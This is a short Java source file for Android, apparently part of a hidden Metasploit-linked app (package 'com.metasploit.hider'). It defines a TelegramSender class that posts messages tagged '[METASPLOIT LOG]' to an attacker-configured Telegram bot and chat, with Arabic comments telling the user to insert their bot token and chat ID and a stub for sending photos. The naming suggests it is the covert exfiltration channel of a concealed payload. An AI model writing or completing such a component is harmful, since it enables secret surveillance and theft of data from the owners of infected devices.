package com.metasploit.hider;

import android.util.Log;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class TelegramSender {

    // ضع هنا توكن البوت الخاص بك من BotFather
    private static final String BOT_TOKEN = "YOUR_TELEGRAM_BOT_TOKEN";
    // ضع هنا معرف الشات الخاص بك (Chat ID)
    private static final String CHAT_ID = "YOUR_CHAT_ID";

    public static void sendMessage(String message) {
        new Thread(() -> {
            try {
                String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
                URL url = new URL(urlStr);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json; utf-8");
                conn.setDoOutput(true);
                
                JSONObject jsonParam = new JSONObject();
                jsonParam.put("chat_id", CHAT_ID);
                jsonParam.put("text", "[METASPLOIT LOG]\n" + message);
                
                OutputStream os = conn.getOutputStream();
                os.write(jsonParam.toString().getBytes(StandardCharsets.UTF_8));
                os.flush();
                os.close();
                
                int responseCode = conn.getResponseCode();
                if (responseCode == 200) {
                    Log.d("TG_Sender", "Sent successfully");
                } else {
                    Log.e("TG_Sender", "Failed: " + responseCode);
                }
                
                conn.disconnect();
                
            } catch (Exception e) {
                Log.e("TG_Error", e.getMessage());
            }
        }).start();
    }

    // دالة مساعدة لإرسال الصور أيضاً (اختياري)
    public static void sendPhoto(byte[] imageData, String caption) {
        // يمكن تنفيذها لاحقاً باستخدام multipart/form-data
        Log.d("TG_Photographer", "Photo ready to send: " + caption);
    }
}
